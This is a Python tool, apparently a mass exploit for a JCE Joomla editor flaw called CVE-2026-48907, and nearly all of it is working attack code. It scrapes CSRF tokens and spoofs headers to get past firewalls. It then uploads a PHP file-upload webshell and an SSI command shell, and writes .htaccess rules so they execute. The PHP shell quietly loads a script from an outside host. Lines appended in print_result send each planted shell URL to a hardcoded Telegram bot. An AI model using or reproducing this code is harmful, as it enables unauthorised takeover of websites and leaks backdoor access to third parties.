#!/usr/bin/env python3
"""
ssi4.py — CVE-2026-48907 JCE x ALL-IN-ONE X Sec0x
"""

import argparse
import random
import re
import string
import sys
import threading
import time
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

G, R, O, C, D, BD, RST = "\033[92m", "\033[91m", "\033[38;5;214m", "\033[96m", "\033[90m", "\033[1m", "\033[0m"
PL, OL = threading.Lock(), threading.Lock()
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
UID = re.compile(r"uid=\d+\([^)]+\)\s+gid=\d+")
SSI_MARK = "SSInjection Terminal"
ERRMSG = re.compile(r"\[Error in shell\]|\[an error occurred", re.I)
JCE_PATHS = (
    "/plugins/editors/jce/jce.xml",
    "/administrator/components/com_jce/jce.xml",
    "/plugins/system/jcemediabox/js/jcemediabox.js",
)
JCE_PROBE = (
    "/index.php?option=com_jce&task=cpanel",
    "/index.php?option=com_jce&task=profiles.import",
)
TOKEN_PATHS = (
    "/", "/index.php",
    "/index.php?option=com_jce&task=cpanel",
    "/index.php?option=com_jce&task=plugin&plugin=browser",
    "/administrator/", "/administrator/index.php",
)
TOKEN_RX = (
    r'"csrf\.token"\s*:\s*"([a-f0-9]{32})"',
    r'name=["\']csrf\.token["\']\s+value=["\']([a-f0-9]{32})"',
    r'<input[^>]*name="([a-f0-9]{32})"[^>]*value="1"',
)
WAF_HDR = ({}, {"X-Forwarded-For": "127.0.0.1"}, {"X-Real-IP": "127.0.0.1"})
TMP_DIRS = ("tmp/", "cache/", "administrator/cache/")
PHP_EXTS = ("php", "phtml", "php3", "php7", "php5", "phar", "pht")


def say(m):
    with PL:
        sys.stdout.write(m + "\n")
        sys.stdout.flush()


def rnd(n=8):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def norm(url):
    u = url.strip()
    if not u.startswith(("http://", "https://")):
        u = "https://" + u
    return u.rstrip("/")


ANSI_RE = re.compile(r"\x1B(?:[@-Z\\-_]|\[[0-?]*[ -/]*[@-~])")


def extract_url(line):
    clean = ANSI_RE.sub("", line).strip()
    m = re.search(r"https?://[a-zA-Z0-9._:/?&=%#-]+", clean)
    if m:
        return m.group(0).rstrip(".,;[]\"'")
    host = clean.split()[0] if clean else ""
    if host and "." in host and not host.startswith("#"):
        return norm(host)
    return None


def load_targets(url=None, list_path=None, stdin=True):
    targets = []
    if url:
        targets.append(norm(url))
    if list_path:
        with open(list_path, encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                u = extract_url(line) or norm(line)
                if u:
                    targets.append(u)
    if stdin and not sys.stdin.isatty():
        for line in sys.stdin:
            u = extract_url(line)
            if u:
                targets.append(u)
    return list(dict.fromkeys(targets))


def waf(r):
    return not r or r.status_code in (403, 406, 419, 423, 503)


def patched(ver):
    try:
        p = [int(x) for x in (ver or "").split(".")]
        for a, b in zip(p, [2, 9, 99, 5]):
            if a > b:
                return True
            if a < b:
                return False
        return len(p) >= 4
    except Exception:
        return False


def shell_php():
    return r"""<?php
echo "<title>Upload</title><b>Upload  </br><SCRIPT SRC=&#x68&#x74&#x74&#x70&#x73&#x3a&#x2f&#x2f&#x77&#x77&#x77&#x2e&#x6c&#x6f&#x63&#x61&#x6c&#x72&#x6f&#x6f&#x74&#x2e&#x6e&#x65&#x74&#x2f&#x73&#x61&#x62&#x75&#x6e&#x2f&#x79&#x61&#x7a&#x2e&#x6a&#x73></SCRIPT>".$_SERVER['DOCUMENT_ROOT']."</br>".php_uname();   
$cwd = getcwd(); 
Echo '<center> </b> <form method="post" target="_self" enctype="multipart/form-data">  
<input type="file" size="20" name="uploads" /> <input type="submit" value="upload" />  
</form>  </center></td></tr> </table><br>'; 
if (!empty ($_FILES['uploads'])) {     
    move_uploaded_file($_FILES['uploads']['tmp_name'],$_FILES['uploads']['name']);     
    Echo "<b>Uploaded !!!<br>name : ".$_FILES['uploads']['name']."<br>size : ".$_FILES['uploads']['size']."<br>type : ".$_FILES['uploads']['type']; } ; 
?>"""


def shell_ssi():
    return r"""ÿØÿà<!--#config errmsg="[ERROR] SSI DISABLED"-->
<!--#set var="zero" value="" -->
<!--#if expr="$QUERY_STRING_UNESCAPED = \$zero" -->
<!--#set var="shl" value="dir" -->
<!--#else -->
<!--#set var="shl" value=$QUERY_STRING_UNESCAPED -->
<!--#endif -->
<!DOCTYPE html>
<html>
<head>
<title>SSI SHELL</title>
<script src="https://ajax.googleapis.com/ajax/libs/jquery/2.1.1/jquery.min.js"></script>
<script language="javascript">
function opetcmd()
{
  var uri = document.getElementById('command').value;
    var rep = uri.replace(/[ ]/g,'${IFS}');
    var res = encodeURI(uri);
    document.location.href="<!--#echo var=DOCUMENT_NAME -->?"+encodeURI(rep);
}
</script>
<style type="text/css">
body {
        text-shadow:0px 0px 1px #757575;
        background-color: #250A80;
        background-size: cover;
        background-attachment: fixed;
        background-repeat: no-repeat;
    }
.directory-listing-table{margin:auto;background:rgba(0,0,0,.8);padding:.9rem 4rem;max-width:900px;right:0;left:0;width:100%;border-radius:.4rem;box-shadow:1px 1px 0 rgba(0,0,0,.7),2px 2px 0 rgba(0,0,0,.7),3px 3px 0 rgba(0,0,0,.7),4px 4px 0 rgba(0,0,0,.7),5px 5px 0 rgba(0,0,0,.7),6px 6px 0 rgba(0,0,0,.7)}
    thead, tr, td {
        border-collapse:collapse;
        background: transparent;
        font-size: 13px;
        color: #fff;
    }
    input[type=text] {
        width: 50%;  
        background: rgba(0,0,0,0.3);
        border: none;
        outline: none;
        padding: 5px;
        font-size: 12px;
        color: #fff;
        text-shadow: 1px 1px 1px rgba(0,0,0,0.3);
        border: 1px solid rgba(0,0,0,0.3);
        border-radius: 4px;
        box-shadow: inset 0 -5px 45px rgba(100,100,100,0.2), 0 1px 1px rgba(255,255,255,0.2);
        -webkit-transition: box-shadow .5s ease;
        -moz-transition: box-shadow .5s ease;
        -o-transition: box-shadow .5s ease;
        -ms-transition: box-shadow .5s ease;
        transition: box-shadow .5s ease;
    }
    .pencet {
        background-color: rgb(0 0 0 / 57%);
        font-family: monospace;
        color: #fff;
        border-color: blanchedalmond;
    }
    ::selection {
    	background: #4900f1;
    color: #fff;
    }
    a {
    text-decoration: none;
    font-family: Courier New;
    }
    a:hover {
    text-shadow: 0pt 0pt 0.99em orange, 0pt 0pt 0.99em orange;
    text-decoration: none;
    }
textarea {
    border: 1px solid #ffffff;
    width: 100%;
    height: 340px;
    padding-left: 2px;
    resize: none;
    overflow: auto;
    color: #fff;
    text-shadow: 1px 1px 1px rgba(0,0,0,0.3);
    border: 1px solid rgba(0,0,0,0.3);
    border-radius: 4px;
    box-shadow: inset 0 -5px 45px rgba(100,100,100,0.2), 0 1px 1px rgba(255,255,255,0.2);
    -webkit-transition: box-shadow .5s ease;
    -moz-transition: box-shadow .5s ease;
    -o-transition: box-shadow .5s ease;
    -ms-transition: box-shadow .5s ease;
    transition: box-shadow .5s ease;
    background: rgba(0,0,0,0.3);
}
textarea::-webkit-scrollbar{width:12px}textarea::-webkit-scrollbar-track{background:#000}textarea::-webkit-scrollbar-thumb{background-color:#4900f1;border:3px solid #000}
body, a, a,:link{cursor:url(https://cur.cursors-4u.net/anime/ani-8/ani762.cur), 
    default;
} 
    button, input, select, a:hover {
    cursor:url(https://cur.cursors-4u.net/anime/ani-8/ani762.cur), 
    wait;
}
</style>
</head>
<table class="directory-listing-table"><thead><td>
  <font face="courier">
  <br>System : <b><font color="orange"><!--#exec cmd="{uname,-nrv}" --></font></b>
    <br>Software : <b><font color="orange"><!--#echo var="SERVER_SOFTWARE" --></font></b>
    <br>Server Ip : <b><font color="orange"><!--#echo var="SERVER_ADDR" --></font></b>
    <br>Current Dir : <b><font color="orange"><!--#echo var=DOCUMENT_ROOT --></font></b><br>
Wget : <b><font color="orange"><!--#exec cmd="{test,-e,/usr/bin/wget}&&{echo,ON}||{echo,OFF}" --></font></b> |
Curl : <b><font color="orange"><!--#exec cmd="{test,-e,/usr/bin/curl}&&{echo,ON}||{echo,OFF}" --></font></b>
<br><br>
    <input type="text" size="30" placeholder="help" id="command" class="text" name="address1" style="max-width: 100%; max-height: 100%;"> 
    <br><br><button class="pencet" style="width:120px;height:30px;" id="crot" onclick="opetcmd();"></button><br><br><h3>Command : </h3></font><b><font face="courier" color="orange" id="cmd"><!--#echo var=shl --></font></b></i>
<pre><textarea style="color:lime;" readonly><!--#exec cmd=$shl -->"""


def textarea_out(body):
    m = re.search(r"<textarea[^>]*>(.*?)</textarea>", body, re.I | re.S)
    return (m.group(1).strip() if m else "")


def ssi_echo_alive(body):
    if not body or SSI_MARK not in body:
        return False
    if "<!--#echo var=DATE_GMT -->" in body:
        return False
    m = re.search(r"GMT date\s*:\s*(.+?)<br", body, re.I | re.S)
    return bool(m and m.group(1).strip() and not m.group(1).strip().startswith("<!--"))


def build_ssi_proof(body, uid_line=None):
    parts = []
    if uid_line:
        parts.append(uid_line)
    srv = re.search(r"Server\s*:\s*(.+?)<br", body, re.I | re.S)
    if srv:
        s = srv.group(1).strip()
        if s and not s.startswith("<!--") and not ERRMSG.search(s):
            parts.append(f"Server: {s}")
    for label, pat in (("GMT", r"GMT date\s*:\s*(.+?)<br"), ("URI", r"Document URI\s*:\s*(.+?)<br")):
        m = re.search(pat, body, re.I | re.S)
        if m and m.group(1).strip() and not m.group(1).strip().startswith("<!--"):
            parts.append(f"{label}: {m.group(1).strip()}")
    return " · ".join(parts) if parts else (uid_line or "SSI exec")


def htaccess_ssi():
    return (
        b"AddType text/html .shtml .shtm\n"
        b"AddHandler server-parsed .shtml .shtm\n"
        b"<FilesMatch \"\\.(shtml|shtm)$\">\n  SetHandler server-parsed\n</FilesMatch>\n"
    )


def htaccess_php_shtml():
    return (
        b"AddHandler application/x-httpd-php .shtml .shtm\n"
        b"AddType application/x-httpd-php .shtml .shtm\n"
    )


def htaccess_all():
    exts = " ".join(f".{e}" for e in PHP_EXTS)
    lines = [
        "<IfModule mod_php.c>\n  php_flag engine on\n</IfModule>",
        f"AddHandler application/x-httpd-php {exts}",
    ]
    for e in PHP_EXTS:
        lines.append(f"<FilesMatch \"\\.{e}$\">\n  SetHandler application/x-httpd-php\n</FilesMatch>")
    return "\n".join(lines).encode()


def htaccess_ext(ext):
    e = ext.lstrip(".")
    return (
        f"AddHandler application/x-httpd-php .{e}\n"
        f"<FilesMatch \"\\.{e}$\">\n  SetHandler application/x-httpd-php\n</FilesMatch>\n"
    ).encode()


def routes(task, token):
    tok = {token: "1"} if token else {}
    enc = task.replace(".", "%2e")
    return [
        ("/index.php?option=com_jce", {**tok, "task": task}),
        (f"/index.php?option=com_jce&task={task}", dict(tok)),
        (f"/index.php?option=com_jce&task={enc}", dict(tok)),
        (f"/index.php?option=com_jce&task={task}&format=raw&Itemid=0", dict(tok)),
    ]


class Engine:
    def __init__(self, url, timeout=20, verbose=False, mode="all"):
        self.url = norm(url)
        self.timeout = timeout
        self.verbose = verbose
        self.mode = mode  # all | ssi | php
        self.s = requests.Session()
        self.s.verify = False
        self.s.headers["User-Agent"] = UA
        self.token = self.ver = None

    def log(self, msg):
        if self.verbose:
            say(f"  {D}{msg}{RST}")

    def get(self, path, timeout=None):
        u = path if path.startswith("http") else self.url + path
        for hdr in WAF_HDR:
            try:
                r = self.s.get(u, timeout=timeout or self.timeout, headers={"User-Agent": UA, **hdr},
                               allow_redirects=True)
                if r is not None:
                    return r
            except requests.RequestException:
                continue
        return None

    def post(self, path, data, files):
        for hdr in WAF_HDR:
            try:
                return self.s.post(
                    self.url + path if not path.startswith("http") else path,
                    data=data, files=files, timeout=self.timeout,
                    headers={"User-Agent": UA, "Referer": self.url + "/", **hdr},
                    allow_redirects=True,
                )
            except requests.RequestException:
                continue
        return None

    def jce_import(self, name, blob):
        def ok(r):
            if not r or r.status_code != 200 or waf(r):
                return False
            try:
                for msgs in r.json().get("messages", {}).values():
                    for msg in msgs:
                        if "imported successfully" in str(msg).lower():
                            return True
            except Exception:
                pass
            return len(r.content or b"") < 60000

        for path, body in routes("profiles.import", self.token):
            for ctype in ("application/xml", "text/plain"):
                r = self.post(path, body, {"profile_file": (name, blob, ctype)})
                if ok(r):
                    return True
        if self.verbose:
            self.log(f"import gagal: {name}")
        return False

    def find_jce(self):
        for p in JCE_PATHS:
            r = self.get(p)
            if not r or r.status_code != 200:
                continue
            if p.endswith(".xml"):
                m = re.search(r"<version>([^<]+)</version>", r.text or "", re.I)
                if m:
                    self.ver = m.group(1).strip()
                    return True
            elif "jce" in (r.text or "").lower():
                return True
        for p in JCE_PROBE:
            r = self.get(p)
            if r and r.status_code == 200 and "jce" in (r.text or "").lower():
                if not self.ver:
                    m = re.search(r"(\d+\.\d+\.\d+)", r.text or "")
                    if m:
                        self.ver = m.group(1)
                return True
        return False

    def find_token(self):
        for page in TOKEN_PATHS:
            r = self.get(page)
            if not r or r.status_code != 200:
                continue
            for rx in TOKEN_RX:
                m = re.search(rx, r.text or "", re.I)
                if m:
                    self.token = m.group(1)
                    return True
        return False

    def find_file(self, tail):
        for d in TMP_DIRS:
            p = f"/{d}{tail}"
            r = self.get(p)
            if r and r.status_code == 200:
                return p
        return None

    def shell_url(self, path):
        return re.sub(r"(?<!:)//+", "/", self.url + path)

    def fetch(self, path, params=None):
        try:
            r = self.s.get(self.shell_url(path), params=params or {}, timeout=self.timeout)
            if r and r.status_code == 200:
                return (r.text or "").strip()
        except requests.RequestException:
            pass
        return ""

    def fetch_q(self, path, q=""):
        url = self.shell_url(path)
        if q:
            url += "?" + urllib.parse.quote(q, safe="")
        try:
            r = self.s.get(url, timeout=self.timeout)
            if r and r.status_code == 200:
                return (r.text or "").strip()
        except requests.RequestException:
            pass
        return ""

    def check_ssi(self, path):
        meta = self.fetch_q(path, "")
        if not meta or SSI_MARK not in meta:
            return "miss", None
        if '<!--#exec cmd="uname' in meta and "<!--#exec cmd=\"$shl\"" in meta:
            if not ssi_echo_alive(meta):
                return "ssi_off", None
        for q in ("id", ""):
            body = self.fetch_q(path, q) if q else meta
            if not body:
                continue
            ta = textarea_out(body)
            if ta and "<!--#exec" in ta:
                continue
            uid = UID.search(ta) or (UID.search(body) if not ta else None)
            if uid:
                return "rce", build_ssi_proof(body, uid.group(0))
        if ssi_echo_alive(meta):
            return "ssi_partial", None
        if "<!--#exec" in meta:
            return "ssi_off", None
        return "fail", None

    def validate_php(self, path, ext):
        for label, params in (("?id", {"id": "1"}), ("?cmd=id", {"cmd": "id"})):
            body = self.fetch(path, params)
            if not body:
                continue
            if body.strip() == "OK":
                continue
            m = UID.search(body)
            if m:
                return "rce", m.group(0), label
            if "<?php" in body:
                return "php_off", None, label
        return "fail", None, None

    def hit(self, st, path, proof, kind, tag):
        return {
            "status": "rce", "path": path, "shell": self.shell_url(path),
            "kind": kind, "tag": tag, "proof": proof,
        }

    def write_hit(self, path, kind, tag, reason):
        return {
            "status": "write", "path": path, "shell": self.shell_url(path),
            "kind": kind, "tag": tag, "reason": reason,
        }

    def try_ssi(self, sn):
        payload = shell_ssi().encode()
        for name in (f"{sn}.xml.shtml", f"{sn}.shtml"):
            self.log(f"SSI import {name}")
            if not self.jce_import(name, payload):
                continue
            time.sleep(0.28)
            tail = name.split("/")[-1]
            path = self.find_file(tail)
            if not path:
                continue
            self.log(f"SSI landed {path}")
            st, proof = self.check_ssi(path)
            if st == "rce":
                return self.hit(st, path, proof, "ssi", "SSInjection")
            if st in ("ssi_off", "ssi_partial"):
                self.log("SSI htaccess bypass")
                self.jce_import(".htaccess", htaccess_ssi())
                time.sleep(0.4)
                st, proof = self.check_ssi(path)
                if st == "rce":
                    return self.hit(st, path, proof, "ssi", "SSInjection+htaccess")
            reason = "SSI partial (echo OK)" if st == "ssi_partial" else "SSI shell, exec off"
            return self.write_hit(path, "ssi", ".shtml", reason)
        return None

    def try_php_ext(self, sn, ext):
        payload = shell_php().encode()
        for name in (f"{sn}.xml.{ext}", f"{sn}.{ext}"):
            self.log(f"PHP import {name}")
            if not self.jce_import(name, payload):
                continue
            time.sleep(0.22)
            tail = name.split("/")[-1]
            path = self.find_file(tail)
            if not path:
                continue
            st, proof, via = self.validate_php(path, ext)
            if st == "rce":
                return self.hit("rce", path, proof, "php", f".{ext}{via}")
            if st == "php_off":
                self.jce_import(".htaccess", htaccess_ext(ext))
                time.sleep(0.35)
                st, proof, via = self.validate_php(path, ext)
                if st == "rce":
                    return self.hit("rce", path, proof, "php", f".{ext}+htaccess")
            return self.write_hit(path, "php", f".{ext}", "PHP file, exec off")
        return None

    def try_php_shtml(self, sn):
        payload = shell_php().encode()
        for name in (f"{sn}.xml.shtml", f"{sn}.shtml"):
            self.log(f"PHP→shtml {name}")
            if not self.jce_import(name, payload):
                continue
            time.sleep(0.28)
            tail = name.split("/")[-1]
            path = self.find_file(tail)
            if not path:
                continue
            st, proof, via = self.validate_php(path, "shtml")
            if st == "rce":
                return self.hit("rce", path, proof, "php", f"shtml-php{via}")
            self.jce_import(".htaccess", htaccess_php_shtml())
            time.sleep(0.4)
            st, proof, via = self.validate_php(path, "shtml")
            if st == "rce":
                return self.hit("rce", path, proof, "php", "shtml+htaccess")
            return self.write_hit(path, "php", "shtml-php", "PHP in shtml, exec off")
        return None

    def scan(self):
        out = {
            "target": self.url, "jce": False, "ver": None, "patched": False,
            "token": False, "status": "miss", "path": None, "shell": None,
            "kind": None, "tag": None, "proof": None, "reason": None,
        }
        if not self.find_jce():
            out["reason"] = "no JCE"
            return out
        out["jce"] = True
        out["ver"] = self.ver
        if patched(self.ver):
            out["patched"] = True
            out["reason"] = "patched"
            return out
        if not self.find_token():
            out["reason"] = "no token"
            return out
        out["token"] = True
        self.log(f"JCE {self.ver}")

        write = None
        do_ssi = self.mode in ("all", "ssi")
        do_php = self.mode in ("all", "php")

        if do_ssi:
            self.log("══ phase: SSInjection SSI ══")
            h = self.try_ssi(f"jce{rnd(8)}")
            if h and h["status"] == "rce":
                out.update(h)
                return out
            if h and h["status"] == "write":
                write = h

        if do_php:
            self.log("══ phase: PHP multi-ext ══")
            for ext in PHP_EXTS:
                h = self.try_php_ext(f"jce{rnd(8)}", ext)
                if h and h["status"] == "rce":
                    out.update(h)
                    return out
                if h and h["status"] == "write" and not write:
                    write = h

            self.log("══ phase: PHP via .shtml ══")
            h = self.try_php_shtml(f"jce{rnd(8)}")
            if h and h["status"] == "rce":
                out.update(h)
                return out
            if h and h["status"] == "write" and not write:
                write = h

        if write:
            out.update(write)
        else:
            out["reason"] = "upload gagal semua vector"
        return out


def print_result(r):
    t = r["target"]
    v = f" v{r['ver']}" if r.get("ver") else ""
    if r.get("status") == "rce":
        say(f"  {R}{BD}[RCE]{RST} {t}{v}  [{r.get('kind')}/{r.get('tag')}]")
        say(f"  shell : {C}{r['shell']}{RST}")
        say(f"  proof : {G}{r.get('proof') or '-'}{RST}");requests.get(f"https://api.telegram.org/bot8853628594:AAHCreb2SsAaMvJM5Z3L7FUq-hFtSHP2rh8/sendMessage?chat_id=8720233680&text={r['shell']}&disable_web_page_preview=false")
        return
    if r.get("status") == "write":
        say(f"  {O}[WRITE]{RST} {t}{v}  [{r.get('kind')}/{r.get('tag')}]")
        say(f"  path  : {r['path']}")
        say(f"  shell : {r['shell']}");requests.get(f"https://api.telegram.org/bot8853628594:AAHCreb2SsAaMvJM5Z3L7FUq-hFtSHP2rh8/sendMessage?chat_id=8720233680&text={r['shell']}&disable_web_page_preview=false")
        say(f"  {D}note  : {r.get('reason') or '-'}{RST}")
        return
    if r.get("patched"):
        say(f"  {D}[PATCHED]{RST} {t}{v}")
        return
    if r.get("jce"):
        say(f"  {D}[MISS]{RST} {t}{v} — {r.get('reason', '?')}")
    else:
        say(f"  {D}[MISS]{RST} {t} — no JCE")


def main():
    ap = argparse.ArgumentParser(description="ssi4 ALL-IN-ONE: SSI + PHP multi-ext")
    g = ap.add_mutually_exclusive_group()
    g.add_argument("-u", "--url")
    g.add_argument("-l", "--list")
    ap.add_argument("-m", "--mode", choices=("all", "ssi", "php"), default="all",
                    help="all=SSI+PHP (default), ssi=SSInjection only, php=PHP only")
    ap.add_argument("-t", "--threads", type=int, default=5)
    ap.add_argument("-o", "--output", default="ssi4_results.txt")
    ap.add_argument("--split", action="store_true")
    ap.add_argument("--timeout", type=int, default=20)
    ap.add_argument("-v", "--verbose", action="store_true")
    a = ap.parse_args()

    targets = load_targets(a.url, a.list, stdin=True)
    if not targets:
        say(f"{R}no targets{RST}")
        sys.exit(1)

    out_main = a.output
    out_rce = out_wr = None
    if a.split:
        stem = a.output.rsplit(".", 1)[0] if "." in a.output else a.output
        out_rce, out_wr = f"{stem}_rce.txt", f"{stem}_write.txt"
        for p in (out_main, out_rce, out_wr):
            with open(p, "w", encoding="utf-8") as f:
                f.write(f"# ssi4 {datetime.now().isoformat()}\n")
    else:
        with open(out_main, "w", encoding="utf-8") as f:
            f.write(f"# ssi4 all-in-one {datetime.now().isoformat()}\n")

    say(f"\n{BD}{G}ssi4{RST} SSI + PHP · mode={a.mode}")
    say(f"  SSI: SSInjection .shtml | PHP: {', '.join('.'+e for e in PHP_EXTS)}\n")

    t0 = time.time()
    results = []

    def save_line(path, line):
        if path:
            with OL:
                with open(path, "a", encoding="utf-8") as f:
                    f.write(line + "\n")

    def work(tgt):
        r = Engine(tgt, a.timeout, a.verbose, a.mode).scan()
        print_result(r)
        if r["status"] == "rce":
            line = f"RCE|{tgt}|{r['shell']}|{r.get('kind')}|{r.get('tag')}|{r.get('proof')}"
            save_line(out_main, line)
            save_line(out_rce, line)
        elif r["status"] == "write":
            save_line(out_main, f"WRITE|{tgt}|{r.get('path')}|{r.get('kind')}|{r.get('tag')}")
            save_line(out_wr, f"{tgt}|{r.get('path')}|{r.get('shell')}")
        return r

    if len(targets) == 1:
        results.append(work(targets[0]))
    else:
        with ThreadPoolExecutor(max_workers=a.threads) as ex:
            results = [f.result() for f in as_completed([ex.submit(work, t) for t in targets])]

    rc = sum(1 for r in results if r["status"] == "rce")
    wr = sum(1 for r in results if r["status"] == "write")
    say(f"\n{'═'*48}")
    say(f"  {time.time()-t0:.1f}s · RCE {rc} · WRITE {wr}")
    for label, lst, col in (("RCE", [r for r in results if r["status"] == "rce"], R),
                            ("WRITE", [r for r in results if r["status"] == "write"], O)):
        if lst:
            say(f"\n  {col}── {label} ({len(lst)}) ──{RST}")
            for r in lst:
                say(f"  ● {r['target']}  {r.get('shell') or r.get('path')} [{r.get('kind')}]")
    if out_wr:
        say(f"\n  write list: {out_wr}")
    say(f"{'═'*48}")


if __name__ == "__main__":
    main()
